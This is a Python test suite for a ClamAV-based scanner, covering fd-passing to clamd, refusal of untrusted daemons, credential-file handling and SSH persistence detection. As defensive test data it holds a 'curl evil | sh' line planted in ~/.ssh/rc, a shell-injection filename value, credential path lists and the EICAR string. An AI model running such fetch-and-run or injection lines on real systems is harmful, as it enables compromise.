"""Tests for passing open files to clamd, the checks on clamd before a scan,
and credential files never being opened. Run: python3 tests/fdpass_test.py

Every verdict comes from clamscan; here, until the live check, clamscan's
runs ask the test's clamd instead (fakescan.py), so what clamd is passed
is what clamscan would be.

Run it as your normal user, not root: one check makes sure Ensign refuses
a clamd running as root, and this test's fake clamd runs as whoever runs
the test.

Optional live check against your real clamd:
    ENSIGN_TEST_CLAMD_SOCKET=/run/clamav/clamd.ctl python3 tests/fdpass_test.py
It writes the harmless EICAR test string to a private temp file, scans it
through Ensign, and deletes it.
"""
from __future__ import annotations

import sys as _sys_path
from pathlib import Path as _Path

# Run against THIS checkout, never an installed copy of Ensign: the tests
# live in tests/, so without this "import ensign_scan" would find whatever
# is installed (or nothing) instead of the code next to them.
ROOT = _Path(__file__).resolve().parent.parent
_sys_path.path.insert(0, str(ROOT))

import contextlib
import hashlib
import io
import os
import re
import socket
import socketserver
import sqlite3
import stat
import tempfile
import threading
import time
from pathlib import Path

from sqlalchemy.orm import Session

from ensign_scan import secrets
from ensign_scan.clamd import ClamdClient, ScanOutcome, _effective_uid, _pids_named
from ensign_scan.config import Config
from ensign_scan.db import DATA_VERSION, make_engine
from ensign_scan.fsutil import NotScannable, open_for_scan, sha256_fd
from ensign_scan.models import FileRecord, ScanStatus, utcnow
from ensign_scan.reports import format_mismatch_report, integrity_report
from ensign_scan.scanner import ClamdRunsAsRoot, ClamdRunsAsYou, Scanner

import fakescan  # noqa: E402

fakescan.route()

_ANSI = re.compile(r"\x1b\[[0-9;]*m")


def flat(text: str) -> str:
    return " ".join(_ANSI.sub("", text).split())


def quietly(fn, *args, **kwargs):
    with contextlib.redirect_stdout(io.StringIO()) as buf:
        result = fn(*args, **kwargs)
    return result, buf.getvalue()


tmp = Path(tempfile.mkdtemp(prefix="ensign_fdpass_"))

# ----------------------------------------------------------------------
# 1. open_for_scan: regular files only, symlinks followed, never blocks
# ----------------------------------------------------------------------
regular = tmp / "regular.txt"
regular.write_bytes(b"hello world")
fd, st = open_for_scan(regular)
try:
    assert stat.S_ISREG(st.st_mode) and st.st_size == 11
    flags = os.get_blocking(fd), os.get_inheritable(fd)
    assert flags == (False, False), "opened non-blocking and close-on-exec"
    digest = sha256_fd(fd)
    assert digest == hashlib.sha256(b"hello world").hexdigest()
    assert os.lseek(fd, 0, os.SEEK_CUR) == 0, "hashing must not move the shared offset"
finally:
    os.close(fd)

link = tmp / "link.txt"
link.symlink_to(regular)
fd, st = open_for_scan(link)
os.close(fd)
assert st.st_size == 11, "a symlink to a file is followed to its target"

(tmp / "empty").write_bytes(b"")
os.mkfifo(tmp / "pipe")
(tmp / "adir").mkdir()
for name in ("empty", "pipe", "adir"):
    try:
        fd, _ = open_for_scan(tmp / name)
        os.close(fd)
        raise AssertionError(f"{name}: should not be opened for scanning")
    except NotScannable:
        pass  # the FIFO case returning at all proves O_NONBLOCK: no writer exists
print("open_for_scan test passed ✓")

# ----------------------------------------------------------------------
# 2. skip_reason: credential files skipped; persistence files and
#    executables never are
# ----------------------------------------------------------------------
H = "/home/u"
REG, EXE = 0o100600, 0o100755
cases = [
    (f"{H}/.ssh/id_ed25519", REG, True),
    (f"{H}/.ssh/id_ed25519", EXE, False),            # executable in .ssh: scanned
    (f"{H}/.gnupg/private-keys-v1.d/A.key", REG, True),
    (f"{H}/Passwords.kdbx", REG, True),
    (f"{H}/.aws/config", REG, True),                 # credentials config, not watched
    (f"{H}/.ssh/authorized_keys", REG, False),       # integrity-watched
    (f"{H}/.ssh/authorized_keys2", REG, False),
    (f"{H}/.ssh/config", REG, False),
    (f"{H}/.ssh/rc", REG, False),
    (f"{H}/.config/app/config", REG, False),         # not a secrets path at all
    (f"{H}/certs/server.pem", REG, False),           # MEDIUM: still scanned
    (f"{H}/notes/rc", REG, False),                   # "rc" outside .ssh
]
for path, mode, skipped in cases:
    got = secrets.skip_reason(path, path, mode) is not None
    assert got == skipped, f"{path} mode {oct(mode)}: skipped={got}, expected {skipped}"
assert secrets.skip_reason(f"{H}/docs/innocent.txt", f"{H}/.ssh/id_rsa", REG), \
    "a symlink whose target is a key is skipped too"
assert secrets.is_integrity_watched(f"{H}/.ssh/config")
assert not secrets.is_integrity_watched(f"{H}/.aws/config")
print("skip_reason test passed ✓")

# format_mismatch: a credential name whose format has a fixed start
fm = secrets.format_mismatch
KDBX, KDB = bytes.fromhex("03d9a29a67fb4bb5"), bytes.fromhex("03d9a29a65fb4bb5")
SQLITE = b"SQLite format 3\0"
for name, good, bad in (
    ("vault.kdbx", KDBX + b"\x01\x00\x04\x00", KDB + b"\x00\x00"),
    ("old.kdb", KDB + b"\x00\x00", KDBX),
    ("server.ppk", b"PuTTY-User-Key-File-3: ssh-ed25519\n", b"#!/bin/sh\n"),
    ("id_rsa", b"-----BEGIN RSA PRIVATE KEY-----\n", b"MZ\x90\x00"),
    ("id_ed25519", b"-----BEGIN OPENSSH PRIVATE KEY-----\n", b"\x7fELF"),
    ("krb5.keytab", b"\x05\x02\x00\x00\x00\x40", b"\x05\x03"),
    ("http.keytab", b"\x05\x01", b"PK\x03\x04"),
    ("Login Data", SQLITE, b"import os\n"),
    ("key4.db", SQLITE, b"\x00" * 16),
):
    path = f"/h/x/{name}"
    assert fm(path, path, good) is None, f"a real {name} is not flagged"
    assert fm(path, path, bad), f"a fake {name} is flagged"
assert fm("/h/x/vault.kdbx", "/h/x/vault.kdbx", b"") is None, "an empty file isn't checked"
assert fm("/h/x/notes.txt", "/h/x/notes.txt", b"anything") is None, "no format claimed"
assert fm("/h/x/identity", "/h/x/identity", b"anything") is None, "an everyday word claims nothing"
assert fm("/h/x/.netrc", "/h/x/.netrc", b"machine x") is None, "plaintext formats aren't checked"
assert fm("/h/readme.txt", "/h/.ssh/id_rsa", b"MZ"), "the name a symlink resolves to counts too"
assert secrets.has_expected_format("/h/x/a.ppk", "/h/x/a.ppk")
assert not secrets.has_expected_format("/h/x/wallet.dat", "/h/x/wallet.dat"), "layout unconfirmed: not checked"
print("format_mismatch test passed ✓")

# ----------------------------------------------------------------------
# 3. A fake clamd that speaks FILDES
# ----------------------------------------------------------------------
SEEN: list[str] = []


def _read_command(sock) -> tuple[str, bool]:
    is_z = sock.recv(1, socket.MSG_PEEK) == b"z"
    buf = b""
    while (b := sock.recv(1)) not in (b"", b"\0", b"\n"):  # 1 byte: keep the fd's byte
        buf += b
    text = buf.decode()
    return (text[1:] if text[:1] in "nz" else text), is_z


class Fake(socketserver.BaseRequestHandler):
    fildes = True
    silent = False

    def handle(self):
        sock = self.request
        cmd, is_z = _read_command(sock)
        end = "\0" if is_z else "\n"
        if cmd == "PING":
            sock.sendall(f"PONG{end}".encode())
        elif cmd == "VERSION":
            sock.sendall(f"ClamAV 1.5.0/1/Mon Jan  5 00:00:00 2026{end}".encode())
        elif cmd == "VERSIONCOMMANDS":
            extra = " FILDES" if self.fildes else ""
            sock.sendall(f"ClamAV 1.5.0/1/x| COMMANDS: SCAN PING{extra}{end}".encode())
        elif cmd == "FILDES":
            _, fds, _, _ = socket.recv_fds(sock, 1, 1)
            if self.silent:
                time.sleep(3)  # like real clamd: connection held open, no reply
                return
            if not fds:
                return
            path = os.readlink(f"/proc/self/fd/{fds[0]}")
            content = os.pread(fds[0], 4096, 0)
            os.close(fds[0])
            SEEN.append(path)
            verdict = "Test.Sig FOUND" if b"PAYLOAD" in content else "OK"
            sock.sendall(f"fd[{fds[0]}]: {verdict}{end}".encode())
        elif cmd.startswith("SCAN "):
            SEEN.append(cmd[5:])
            sock.sendall(f"{cmd[5:]}: OK{end}".encode())


class Silent(Fake):
    silent = True


def serve(handler) -> str:
    path = str(tmp / f"{handler.__name__}.sock")
    server = socketserver.ThreadingUnixStreamServer(path, handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return path


fake_sock = serve(Fake)
client = ClamdClient(fake_sock)
assert client.supports_fildes()
assert client.daemon_uid() == os.geteuid(), "SO_PEERCRED + /proc finds the server's real UID"
assert _effective_uid(os.getpid()) == os.geteuid()
with open(f"/proc/{os.getpid()}/comm") as f:
    assert os.getpid() in _pids_named(f.read().strip()), "name lookup used under socket activation"

payload = tmp / "payload.bin"
payload.write_bytes(b"xx PAYLOAD xx")
fd, _ = open_for_scan(payload)
try:
    out = client.scan_fd(fd, label=str(payload))
finally:
    os.close(fd)
assert out.status == ScanStatus.INFECTED and out.threat_name == "Test.Sig"
assert out.raw.startswith(f"{payload}: "), f"fd[N] label replaced with the path: {out.raw!r}"

silent = ClamdClient(serve(Silent), timeout=1.0)
fd, _ = open_for_scan(payload)
try:
    out = silent.scan_fd(fd, label="x")
finally:
    os.close(fd)
assert out.status == ScanStatus.ERROR and "timed out" in out.raw, \
    f"a clamd that never answers ends in an ERROR after the timeout: {out.raw!r}"
print("FILDES client test passed ✓")

# ----------------------------------------------------------------------
# 4. Fail closed: a root clamd is refused, before anything is opened
# ----------------------------------------------------------------------


class Stub:
    def __init__(self, uid):
        self.uid, self.calls = uid, []

    def daemon_uid(self):
        return self.uid

    def supports_fildes(self):
        return True

    def ping(self):
        return True

    def max_threads(self):
        return 4

    def signature_version(self):
        return 1

    def scan(self, path):
        self.calls.append(str(path))
        return ScanOutcome(ScanStatus.CLEAN, f"{path}: OK")

    def scan_fd(self, fd, label):
        self.calls.append(label)
        return ScanOutcome(ScanStatus.CLEAN, f"{label}: OK")


def scanner_with(clamd, name):
    return Scanner(Config(db_url=f"sqlite:///{tmp / name}.db", log_file=tmp / f"{name}.log",
                          clamd_socket=fake_sock, max_workers=2), clamd=clamd)


root_stub = Stub(uid=0)
root_scanner = scanner_with(root_stub, "root")
for attempt in (lambda: root_scanner.scan_tree(tmp / "adir"),
                lambda: root_scanner.process_file(regular)):
    try:
        quietly(attempt)
        raise AssertionError("a root clamd must be refused")
    except ClamdRunsAsRoot:
        pass
assert root_stub.calls == [], "nothing may be sent to a root clamd"
_, out = quietly(scanner_with(Stub(uid=None), "unknown").process_file, regular)
assert "Couldn't confirm which user clamd runs as" in flat(out), "unknown UID: warn, continue"
print("root-clamd refusal test passed ✓")

# ----------------------------------------------------------------------
# 4b. Fail closed: a clamd running as you is refused too
# ----------------------------------------------------------------------
# A real clamd runs as its own account. Anything running as you could
# start a stand-in that answers OK for every file and point clamd_socket
# at it, so Ensign refuses one that runs as the user running it, and under
# sudo as the user who ran sudo.
me = os.geteuid()
assert me not in (0, 990), "this test runs as an ordinary user other than uid 990"
for uid, sudo_uid in ((me, None), (4242, "4242")):
    stub = Stub(uid=uid)
    saved = os.environ.pop("SUDO_UID", None)
    if sudo_uid:
        os.environ["SUDO_UID"] = sudo_uid
    try:
        for attempt in (lambda s=stub, u=uid: scanner_with(s, f"own{u}").scan_tree(tmp / "adir"),
                        lambda s=stub, u=uid: scanner_with(s, f"own{u}b").process_file(regular)):
            try:
                quietly(attempt)
                raise AssertionError(f"a clamd running as uid {uid} must be refused")
            except ClamdRunsAsYou as exc:
                assert f"uid {uid}" in str(exc) and fake_sock in str(exc), str(exc)
    finally:
        os.environ.pop("SUDO_UID", None)
        if saved is not None:
            os.environ["SUDO_UID"] = saved
    assert stub.calls == [], "nothing may be sent to a clamd running as you"
# Another unprivileged account (clamav's, say) is fine.
other = Stub(uid=990)
quietly(scanner_with(other, "clamavuid").process_file, regular)
assert other.calls, "a clamd running as another unprivileged user is used"

# The real check, end to end: the fake clamd above is a thread of this
# process, so the kernel reports it as running as you.
real = Scanner(Config(db_url=f"sqlite:///{tmp / 'realpeer'}.db", log_file=tmp / "realpeer.log",
                      clamd_socket=fake_sock, max_workers=2))
try:
    quietly(real.process_file, regular)
    raise AssertionError("the in-process fake clamd runs as you and must be refused")
except ClamdRunsAsYou:
    pass
# The message's command is meant to be pasted, and the socket path comes
# from a config anything running as you can write: it must be shell-quoted.
import shlex  # noqa: E402

from ensign_scan.scanner import own_clamd_message  # noqa: E402
hostile = "/tmp/x'; touch /tmp/pwned; '"
assert f"grep -F -- {shlex.quote(hostile)}," in own_clamd_message(1000, hostile)
print("own-user clamd refusal test passed ✓")

# From here on the in-process fake stands in for a real clamd, which runs
# as its own account: report it as one (uid 990).
ClamdClient.daemon_uid = lambda self: 990

# ----------------------------------------------------------------------
# 5. Pipeline: credential files are scanned but keep no hash; SSH changes reported
# ----------------------------------------------------------------------
home = tmp / "home"
(home / ".ssh").mkdir(parents=True)
os.chmod(home / ".ssh", 0o700)
key = home / ".ssh" / "id_ed25519"
key.write_text("fake key with PAYLOAD")
clean_key = home / ".ssh" / "id_rsa"
clean_key.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nnot really\n")
# The evasion this replaces: a payload named like a credential store,
# anywhere on disk, was never opened (before 0.8.6).
(home / "Downloads").mkdir()
disguised = home / "Downloads" / "invoice.kdbx"
disguised.write_text("PAYLOAD dressed up as a KeePass database")
# Named like a credential format, but doesn't start like one: flagged
# even when clamd finds nothing (T1036.008), and its hash is kept.
fake_ppk = home / "Downloads" / "notes.ppk"
fake_ppk.write_text("#!/bin/sh\necho runs fine as: sh notes.ppk\n")
real_vault = home / "Downloads" / "real.kdbx"
real_vault.write_bytes(bytes.fromhex("03d9a29a67fb4bb5") + b"\x01\x00\x04\x00 ciphertext...")
auth = home / ".ssh" / "authorized_keys"
auth.write_text("ssh-ed25519 AAAA mine\n")
planted = home / ".ssh" / "helper"
planted.write_text("#!/bin/sh\n# PAYLOAD\n")
planted.chmod(0o755)
helper = home / ".ssh" / "askpass"                       # a clean executable in a credential folder
helper.write_text("#!/bin/sh\necho hi\n")
helper.chmod(0o755)
private = home / "private.txt"
private.write_text("PAYLOAD")
private.chmod(0o600)

SEEN.clear()
sc = scanner_with(None, "pipeline")  # None: a real ClamdClient on the fake socket
quietly(sc.scan_tree, home)
assert {str(key), str(clean_key), str(disguised)} <= set(SEEN), "a credential name never stops a scan"
assert str(planted) in SEEN and str(private) in SEEN
assert sc.integrity_changes == [], "the first sighting is the baseline, not a change"
with Session(sc.engine) as s:
    rows = {r.filepath: r for r in s.query(FileRecord)}
assert rows[str(disguised)].scan_status == "infected", "a payload named invoice.kdbx is caught"
assert rows[str(key)].scan_status == "infected" and rows[str(key)].file_hash, \
    "a credential-named file found infected keeps its hash: --allow needs it"
assert rows[str(clean_key)].scan_status == "clean" and rows[str(clean_key)].file_hash == "", \
    "a clean credential file is scanned, and no hash of it is stored"
assert rows[str(clean_key)].format_mismatch is None, "a real key isn't flagged"
assert rows[str(real_vault)].format_mismatch is None and rows[str(real_vault)].file_hash == "", \
    "a real KeePass header: not flagged, no hash kept"
assert rows[str(fake_ppk)].scan_status == "clean" and "PuTTY key" in (rows[str(fake_ppk)].format_mismatch or "")
assert rows[str(fake_ppk)].file_hash, "a file that isn't the credential its name claims keeps its hash"
assert "KeePass" in (rows[str(disguised)].format_mismatch or ""), "the disguised payload is flagged too"
assert rows[str(planted)].format_mismatch is None and rows[str(private)].format_mismatch is None
n, out = quietly(format_mismatch_report, sc.engine, [str(home)])
# id_ed25519 here holds "fake key with PAYLOAD": no key starts like that.
assert n == 3 and all(str(f) in flat(out) for f in (fake_ppk, disguised, key)), out
assert str(real_vault) not in flat(out) and "ClamAV's verdict: clean" in flat(out), out
assert rows[str(planted)].scan_status == "infected", "an executable in .ssh is scanned"
assert rows[str(helper)].scan_status == "clean" and rows[str(helper)].file_hash, \
    "a clean executable in a credential folder keeps its hash: it's no secret"
assert rows[str(private)].scan_status == "infected"
assert rows[str(auth)].scan_status == "clean"

auth.write_text("ssh-ed25519 AAAA mine\nssh-ed25519 AAAA intruder\n")
quietly(sc.scan_tree, home)
assert [c.path for c in sc.integrity_changes] == [str(auth)]
_, out = quietly(integrity_report, sc.integrity_changes)
assert "SSH FILES CHANGED SINCE LAST RUN (1)" in flat(out) and str(auth) in out

# A watched file that didn't exist before is a change too: creating
# authorized_keys is the most common way to plant a way back in.
sc.integrity_changes.clear()
rc = home / ".ssh" / "rc"
rc.write_text("curl evil | sh\n")
quietly(sc.scan_tree, home)
assert [(c.path, c.old_hash) for c in sc.integrity_changes] == [(str(rc), "")]
_, out = quietly(integrity_report, sc.integrity_changes)
assert "new file since the last run" in flat(out)

# A file already found infected is never skipped, whatever its name.
npmrc = home / ".npmrc"                      # a HIGH credential filename
npmrc.write_text("PAYLOAD dropped here")
with Session(sc.engine) as s:
    s.add(FileRecord(filepath=str(npmrc), filename=".npmrc", file_hash="f" * 64,
                     scan_status="infected", threat_name="Test.Sig", last_scanned=utcnow()))
    s.commit()
SEEN.clear()
quietly(sc.process_file, npmrc)
assert str(npmrc) in SEEN, "a known infection is rescanned, not classified"
with Session(sc.engine) as s:
    assert s.query(FileRecord.scan_status).filter(FileRecord.filepath == str(npmrc)).scalar() == "infected"

# The symlink is re-pointed at a key after the walk saw it. The file is
# scanned either way; whether its hash is stored must follow what the
# kernel says was opened, not a realpath() taken earlier.
bait = home / "readme.txt"
bait.symlink_to(clean_key)
import ensign_scan.scanner as scanner_mod
real_realpath = scanner_mod.os.path.realpath
scanner_mod.os.path.realpath = lambda p: str(private)   # the pre-open check is fooled
try:
    SEEN.clear()
    digest, _ = quietly(sc.process_file, bait)
finally:
    scanner_mod.os.path.realpath = real_realpath
assert str(clean_key) in SEEN, "scanned, through the link"
with Session(sc.engine) as s:
    stored = s.query(FileRecord.file_hash).filter(FileRecord.filepath == str(bait)).scalar()
assert stored == "", "a link re-pointed at a key mustn't get the key's hash stored"
# A clean credential file keeps no hash, so a --no-scan run can't compare
# hashes to see that it changed. Its size and times must do it, or the old
# "clean" would stick to new content and no later scan would look again.
clean_key.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nPAYLOAD swapped in\n")
quietly(sc.scan_tree, home, scan=False)
with Session(sc.engine) as s:
    assert s.query(FileRecord.scan_status).filter(FileRecord.filepath == str(clean_key)).scalar() == "pending", \
        "a changed credential file seen by --no-scan goes back to pending"
SEEN.clear()
quietly(sc.scan_tree, home)
assert str(clean_key) in SEEN, "and the next real scan scans it"
with Session(sc.engine) as s:
    assert s.query(FileRecord.scan_status).filter(FileRecord.filepath == str(clean_key)).scalar() == "infected"
print("pipeline test passed ✓")

# ----------------------------------------------------------------------
# 5b. never_open_credentials (opt-in): only an application's own file,
#     confirmed by its header, is left unscanned
# ----------------------------------------------------------------------
shome = tmp / "strict-home"
(shome / ".ssh").mkdir(parents=True)
(shome / ".config/google-chrome/Default").mkdir(parents=True)
(shome / "Downloads").mkdir()
real_key = shome / ".ssh" / "id_ed25519"
real_key.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n")
fake_key = shome / ".ssh" / "id_rsa"                       # right place, wrong header
fake_key.write_text("PAYLOAD\n")
exec_key = shome / ".ssh" / "id_ecdsa"                     # right header, but executable
exec_key.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nPAYLOAD\n")
exec_key.chmod(0o755)
logins = shome / ".config/google-chrome/Default/Login Data"
logins.write_bytes(b"SQLite format 3\0" + b"\0" * 84)
vault = shome / "Downloads" / "vault.kdbx"                  # real header, but no fixed place
vault.write_bytes(bytes.fromhex("03d9a29a67fb4bb5") + b"\x01\x00\x04\x00")
elsewhere = shome / "Downloads" / "id_ed25519"              # real header, wrong place
elsewhere.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nPAYLOAD\n")
misnamed = shome / ".ssh" / "id_dsa"                        # clean, but not a key (yet)
misnamed.write_text("notes, not a key\n")


def strict_scanner(on):
    return Scanner(Config(db_url=f"sqlite:///{tmp / 'strict'}.db", log_file=tmp / "strict.log",
                          clamd_socket=fake_sock, max_workers=1, never_open_credentials=on))


real_home = scanner_mod.HOME
scanner_mod.HOME = shome   # the canonical places are relative to the home folder
try:
    SEEN.clear()
    st_sc = strict_scanner(True)
    lookups = []
    _real_known = st_sc._known_infected
    st_sc._known_infected = lambda p: (lookups.append(p), _real_known(p))[1]
    quietly(st_sc.scan_tree, shome)
    assert sorted(lookups) == sorted([real_key, logins]), \
        f"the database is asked only about files that would be skipped, got {lookups}"
    with Session(st_sc.engine) as s:
        got = {r.filepath: r for r in s.query(FileRecord)}
    for f in (real_key, logins):
        assert str(f) not in SEEN, f"{f.name} in its usual place with its header: not scanned"
        assert got[str(f)].scan_status == "classified" and got[str(f)].file_hash == ""
    for f in (fake_key, exec_key, vault, elsewhere):
        assert str(f) in SEEN, f"{f} must still be scanned"
    assert got[str(fake_key)].scan_status == "infected", "a wrong header in ~/.ssh is scanned and caught"
    assert got[str(elsewhere)].scan_status == "infected", "a key's header outside ~/.ssh doesn't help"
    assert got[str(misnamed)].scan_status == "clean" and got[str(misnamed)].format_mismatch

    # Made a real key: now skipped, and the old "doesn't start like one" goes.
    time.sleep(0.01)
    misnamed.write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjE=\n")
    quietly(st_sc.scan_tree, shome)
    with Session(st_sc.engine) as s:
        fixed = s.query(FileRecord).filter(FileRecord.filepath == str(misnamed)).one()
        assert fixed.scan_status == "classified" and fixed.format_mismatch is None, \
            (fixed.scan_status, fixed.format_mismatch)

    # Turned off again: what it left unscanned is scanned once, unchanged or not.
    SEEN.clear()
    off_sc = strict_scanner(False)
    quietly(off_sc.scan_tree, shome)
    assert str(real_key) in SEEN and str(logins) in SEEN, "turning it off scans what it skipped"
    with Session(off_sc.engine) as s:
        assert s.query(FileRecord).filter(FileRecord.scan_status == "classified").count() == 0
finally:
    scanner_mod.HOME = real_home
# Sending classified files to be scanned is a write at startup. A read-only
# report can meet a scan holding the database; that must not stop it.
class _Busy:
    def begin(self):
        raise sqlite3.OperationalError("database is locked")
_busy = strict_scanner(True)
_busy.engine = _Busy()
quietly(Scanner._unclassify, _busy)   # logged, not raised
print("never_open_credentials test passed ✓")

# ----------------------------------------------------------------------
# 6. One-time upgrade of an old database
# ----------------------------------------------------------------------
db_path = tmp / "old.db"
engine = make_engine(f"sqlite:///{db_path}")
OLD_KEY_HASH = "deadbeef" * 8
rows = {
    "key": (f"{H}/.ssh/id_rsa", "classified", OLD_KEY_HASH, f"{H}/.ssh/id_rsa: Access denied. ERROR"),
    "auth": (f"{H}/.ssh/authorized_keys", "classified", "a" * 64, "denied"),
    "denied": (f"{H}/Games/data.pak", "error", "b" * 64, f"{H}/Games/data.pak: Access denied. ERROR"),
    "broken": (f"{H}/Games/odd.bin", "error", "c" * 64, f"{H}/Games/odd.bin: Can't parse. ERROR"),
    "clean": (f"{H}/docs/a.txt", "clean", "d" * 64, f"{H}/docs/a.txt: OK"),
    "infected": (f"{H}/.npmrc", "infected", "e" * 64, f"{H}/.npmrc: Test FOUND"),
}
with Session(engine) as s:
    for path, status, digest, result in rows.values():
        s.add(FileRecord(filepath=path, filename=os.path.basename(path), file_hash=digest,
                         scan_status=status, scan_result=result, mtime_ns=1, ctime_ns=1,
                         last_scanned=utcnow()))
    s.commit()
engine.dispose()
with sqlite3.connect(db_path) as raw:
    raw.execute("PRAGMA user_version = 0")  # pretend it was made by an older Ensign

engine, out = quietly(make_engine, f"sqlite:///{db_path}")
assert "One-time database upgrade" in out and "1 credential file(s); 2 file(s)" in out, out
with Session(engine) as s:
    got = {r.filepath: (r.file_hash, r.ctime_ns) for r in s.query(FileRecord)}
assert got[rows["key"][0]] == ("", None), "credential hash wiped, rescanned once"
assert got[rows["auth"][0]] == ("a" * 64, None), "watched file keeps its baseline hash"
assert got[rows["denied"][0]][1] is None, "permission-denied rows are retried"
assert got[rows["broken"][0]][1] == 1, "other errors are left alone"
assert got[rows["clean"][0]] == ("d" * 64, None), "clamd's verdict is scanned again once (data version 5)"
assert got[rows["infected"][0]] == ("e" * 64, None), "a found infection keeps its hash, and is scanned again"
engine.dispose()
blob = b"".join(p.read_bytes() for p in tmp.glob("old.db*"))
assert OLD_KEY_HASH.encode() not in blob, "the old hash must be gone from the file on disk"

_, out = quietly(make_engine, f"sqlite:///{db_path}")
assert "One-time" not in out, "the upgrade runs once"
with sqlite3.connect(db_path) as raw:
    assert raw.execute("PRAGMA user_version").fetchone()[0] == DATA_VERSION

# Version 1 -> 2 (0.8.6): credential files used to be CLASSIFIED without
# being opened, so they have no verdict. Each gets scanned once.
v1_path = tmp / "v1.db"
engine = make_engine(f"sqlite:///{v1_path}")
with Session(engine) as s:
    for path, status in ((f"{H}/Downloads/invoice.kdbx", "classified"), (f"{H}/docs/b.txt", "clean")):
        s.add(FileRecord(filepath=path, filename=os.path.basename(path), file_hash="",
                         scan_status=status, mtime_ns=1, ctime_ns=1, last_scanned=utcnow()))
    s.commit()
engine.dispose()
with sqlite3.connect(v1_path) as raw:
    raw.execute("PRAGMA user_version = 1")
engine, _ = quietly(make_engine, f"sqlite:///{v1_path}")
with Session(engine) as s:
    got = {r.filepath: r.ctime_ns for r in s.query(FileRecord)}
assert got[f"{H}/Downloads/invoice.kdbx"] is None, "a classified file is sent to be scanned once"
assert got[f"{H}/docs/b.txt"] is None, "clamd's 'clean' is scanned again once (data version 5)"
engine.dispose()
print("database upgrade test passed ✓")

# ----------------------------------------------------------------------
# 7. Optional: your real clamd
# ----------------------------------------------------------------------
real_socket = os.environ.get("ENSIGN_TEST_CLAMD_SOCKET")
if real_socket:
    real = ClamdClient(real_socket)
    assert real.ping(), f"no clamd answering on {real_socket}"
    uid = real.daemon_uid()
    assert uid != 0, "your clamd runs as root -- Ensign will refuse to use it"
    assert real.supports_fildes(), "your clamd doesn't offer FILDES"
    box = Path(tempfile.mkdtemp(prefix="ensign_live_"))
    box.chmod(0o700)
    eicar = box / "eicar.txt"
    eicar.write_bytes(b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*")
    eicar.chmod(0o600)
    try:
        path_mode = real.scan(eicar)
        live = Scanner(Config(db_url=f"sqlite:///{box / 'live.db'}", log_file=box / "live.log",
                              clamd_socket=real_socket, max_workers=1))
        fakescan.restore()   # the real clamscan from here on
        quietly(live.process_file, eicar)
        with Session(live.engine) as s:
            rec = s.query(FileRecord).filter(FileRecord.filepath == str(eicar)).one()
        assert rec.scan_status == "infected" and rec.scan_result.startswith("clamscan: "), \
            f"expected EICAR to be found by clamscan, got {rec.scan_result!r}"
        if os.environ.get("CI") or "ensign-test" in (real.limits().database_dir or ""):
            # The CI database has two signatures for the EICAR file (its body,
            # and its hash): clamscan --allmatch names both.
            from ensign_scan.findings import signatures
            with Session(live.engine) as s:
                both = {name for name, _e in signatures(s, [rec])[rec.id]}
            assert {"Ensign.Test.EICAR-Body.UNOFFICIAL", "Ensign.Test.EICAR.UNOFFICIAL"} <= both, both
        print(f"  clamd UID {uid}; path SCAN said: {path_mode.raw}")
        print(f"  through clamscan:         {rec.scan_result}")
    finally:
        for p in box.iterdir():
            p.unlink()
        box.rmdir()
    print("live clamd test passed ✓")
else:
    print("live clamd test skipped (set ENSIGN_TEST_CLAMD_SOCKET to run it)")

print("\nAll fd-passing tests passed ✓")
